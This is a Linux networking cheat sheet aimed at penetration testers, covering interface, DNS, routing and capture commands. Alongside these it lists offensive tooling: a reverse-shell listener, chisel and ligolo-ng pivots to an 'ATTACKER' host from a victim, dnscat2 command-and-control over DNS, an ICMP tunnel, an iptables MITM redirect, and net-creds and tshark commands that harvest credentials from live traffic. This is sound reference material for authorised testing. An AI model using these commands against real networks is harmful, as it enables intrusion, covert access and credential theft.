# Linux Networking

Commands for inspecting interfaces, DNS, routing, sniffing and diagnostics, plus
the connection tools (nc, socat, ssh) you reach for constantly. Works on
Kali/Debian and most Linux distros.

---

## Interfaces & IP addresses

```bash
ip a                             # all interfaces + IPs (modern)
ip -br a                         # brief one-line-per-interface view
ip -c a                          # colourised
ip link show                     # interfaces + up/down state
ifconfig                         # legacy equivalent

ip addr add 192.168.1.100/24 dev eth0   # assign an IP
ip addr del 192.168.1.100/24 dev eth0   # remove an IP
sudo ip link set eth0 up                # bring up
sudo ip link set eth0 down              # bring down
sudo ip link set eth0 mtu 1400          # change MTU
```

## DNS & name resolution

```bash
dig example.com +short           # just the IP
dig -t MX example.com            # mail servers
dig -t NS example.com            # name servers
dig -t TXT example.com           # TXT records
dig -x 8.8.8.8                   # reverse lookup
dig @8.8.8.8 example.com         # use a specific resolver
dig example.com axfr @ns1.example.com   # zone transfer attempt

host example.com                 # quick lookup
host -t mx example.com           # specific record type
nslookup example.com             # interactive/simple
cat /etc/resolv.conf             # your configured resolvers
resolvectl status                # systemd-resolved view
```

## Routing

```bash
ip route show                    # routing table (modern)
route -n                         # routing table (legacy)
ip route add default via 192.168.1.1      # set default gateway
ip route add 10.0.0.0/24 via 192.168.1.1  # static route
ip route get 8.8.8.8             # which route/interface a destination uses
```

## Diagnostics & tracing

```bash
ping -c 4 example.com            # connectivity (4 packets)
traceroute example.com           # path to a host
traceroute -T -p 443 example.com # TCP traceroute to a port
tracepath example.com            # path + MTU (no root)
mtr example.com                  # live traceroute + ping
mtr -rwc 10 example.com          # report mode, 10 cycles
```

## Connections, ports & sockets

```bash
ss -tuln                         # listening TCP/UDP ports (modern)
ss -tunp                         # with owning process
ss -s                            # summary stats
netstat -tunlp                   # same idea (legacy)
lsof -i :80                      # what's using port 80
lsof -i -P -n                    # all network connections, no name resolution
```

## ARP & neighbours

```bash
ip neigh                         # neighbour (ARP) cache
arp -a                           # ARP table (legacy)
sudo arp-scan --localnet         # discover hosts via ARP
```

## Wireless (quick)

```bash
iwconfig                         # wireless interface details
iw dev                           # modern wireless info
nmcli device status              # NetworkManager overview
nmcli dev wifi list              # scan for Wi-Fi networks
nmcli dev wifi connect SSID password PASS
```
> Full Wi-Fi auditing is in the Wireless section.

## Packet capture

```bash
sudo tcpdump -i eth0                     # capture on eth0
sudo tcpdump -i eth0 -c 10               # 10 packets
sudo tcpdump -i eth0 -w cap.pcap         # write to file (open in Wireshark)
sudo tcpdump -i eth0 port 80             # only port 80
sudo tcpdump -i eth0 host 192.168.1.10   # only one host
sudo tcpdump -i eth0 'tcp port 80 and host 192.168.1.10'   # combined filter
sudo tcpdump -nn -A -i eth0 port 80      # show payload as ASCII
sudo tshark -i eth0 -f "port 53"         # Wireshark CLI with a capture filter
```

## Connection tools (netcat / socat / ssh)

```bash
nc -nv 192.168.1.10 80           # connect / banner grab
nc -lvnp 4444                    # listen on 4444 (reverse-shell catcher)
nc -nv 192.168.1.10 1-1000       # simple port scan
socat TCP-LISTEN:4444,reuseaddr,fork -   # robust listener
socat - TCP:192.168.1.10:80      # connect

ssh user@192.168.1.10                     # shell
scp file user@192.168.1.10:/tmp/          # copy a file over SSH
ssh -L 8080:127.0.0.1:80 user@192.168.1.10   # local port forward (tunnel)
ssh -D 1080 user@192.168.1.10             # dynamic SOCKS proxy (pivoting)
```

## HTTP from the terminal

```bash
curl -I https://example.com      # headers only
curl -s https://example.com      # silent body
curl -L https://example.com      # follow redirects
curl -x http://127.0.0.1:8080 https://example.com   # through a proxy (Burp)
wget -r https://example.com      # recursive download
whois example.com                # registration info
```

## MAC address

```bash
sudo ip link set eth0 down
sudo macchanger -r eth0          # random MAC
sudo macchanger -m 00:11:22:33:44:55 eth0   # specific MAC
sudo macchanger -p eth0          # restore the hardware MAC
sudo ip link set eth0 up
macchanger -s eth0               # show current
```

## Bandwidth & traffic monitoring

```bash
sudo iftop -i eth0               # live bandwidth per connection
nload eth0                       # live in/out throughput
bmon                             # bandwidth monitor (per interface)
sudo iptraf-ng                   # interactive IP traffic monitor
vnstat -i eth0                   # historical usage stats
sudo nethogs eth0                # bandwidth per process
iperf3 -s                        # bandwidth test: server...
iperf3 -c 192.168.1.10           # ...and client
sudo nping --tcp -p 80 192.168.1.10   # craft/probe packets (from nmap suite)
```

## Deep packet analysis

```bash
sudo ngrep -d eth0 -q "password" port 80     # grep live traffic for a string
sudo tshark -i eth0 -Y "http.request"         # Wireshark display filter
sudo tshark -r cap.pcap -Y "http.request.method==POST" -T fields -e http.file_data
sudo tcpdump -r cap.pcap -nn -A               # read a capture as ASCII
```

## Pivoting & tunneling

```bash
# SSH tunnels
ssh -L 8080:127.0.0.1:80 user@192.168.1.10    # local forward (reach their :80 on your :8080)
ssh -R 4444:127.0.0.1:4444 user@192.168.1.10  # remote forward
ssh -D 1080 user@192.168.1.10                 # dynamic SOCKS proxy
sshuttle -r user@192.168.1.10 10.0.0.0/24     # VPN-like routing over SSH

# proxychains over a SOCKS proxy
tail -1 /etc/proxychains4.conf                 # should read: socks5 127.0.0.1 1080
proxychains nmap -sT -Pn 10.0.0.5

# chisel (when SSH isn't available)
./chisel server -p 8000 --reverse              # attacker
./chisel client ATTACKER:8000 R:1080:socks     # victim -> SOCKS on attacker:1080

# ligolo-ng (modern tunneling via a tun interface)
./proxy -selfcert                              # attacker
./agent -connect ATTACKER:11601                # victim
```

## VLAN / namespaces / bridges

```bash
sudo ip link add link eth0 name eth0.10 type vlan id 10   # tag VLAN 10
sudo ip netns add ns1 ; sudo ip netns exec ns1 ip a       # network namespace
sudo ip link add br0 type bridge ; sudo ip link set br0 up
```

## Host firewall quick-look

```bash
sudo iptables -L -n -v           # list iptables rules
sudo nft list ruleset            # list nftables rules
sudo ufw status verbose          # UFW (see the Defense section)
sudo ethtool eth0                # link speed / is a cable plugged in
```

---

# Advanced

## Covert channels / tunnelling over "allowed" protocols

```bash
# DNS tunnel (when only DNS egress is allowed)
# server (authoritative for t.example.com):
iodined -f 10.0.0.1 t.example.com                 # or: dnscat2-server t.example.com
# client:
iodine -f t.example.com                           # gives a tun interface to pivot through
dnscat2-client t.example.com                       # command-and-control over DNS

# ICMP tunnel (ping-only egress)
sudo ptunnel-ng -r ATTACKER -R1 127.0.0.1 -L1 2222 ...   # TCP inside ICMP echo

# HTTP(S) encapsulation
./chisel server -p 443 --reverse            # attacker on 443 (blends with web traffic)
./chisel client https://ATTACKER R:socks
```

## Multi-hop pivoting (reach a network behind a network)

```bash
# ligolo-ng: double pivot via tun interfaces
./proxy -selfcert                                  # attacker
./agent -connect ATTACKER:11601                    # host A (first network)
#   add a route to the 2nd subnet through the A session, start a listener,
#   run a 2nd agent on host B through it -> seamless L3 access, no proxychains
# chisel chain: A forwards to B's SOCKS; stack ssh -D / -L through each hop
```

## Traffic shaping / manipulation

```bash
sudo tc qdisc add dev eth0 root netem delay 100ms loss 2%   # simulate bad links (lab)
sudo tc qdisc del dev eth0 root
# transparent NAT/redirect for MITM (with ip_forward=1)
sudo iptables -t nat -A PREROUTING -i eth0 -p tcp --dport 80 -j REDIRECT --to-port 8080
```

## Policy routing & namespaces

```bash
# force a tool out a specific interface/table (e.g. only the VPN)
sudo ip rule add from 10.8.0.0/24 table 100
sudo ip route add default via 10.8.0.1 table 100
# isolate a process's networking in a namespace
sudo ip netns add lab ; sudo ip netns exec lab bash
```

## Advanced capture & extraction

```bash
# carve credentials / files straight out of live traffic (lab/MITM position)
sudo net-creds -i eth0                     # auto-extract creds from many protocols
sudo tshark -i eth0 -Y 'http.authorization' -T fields -e http.authorization
# extract transferred files from a pcap
tshark -r cap.pcap --export-objects http,./loot
# follow a TCP stream to reconstruct a session
tshark -r cap.pcap -q -z follow,tcp,ascii,0
```

---

<div align="center">

**Author | Gresa Hisa**

</div>
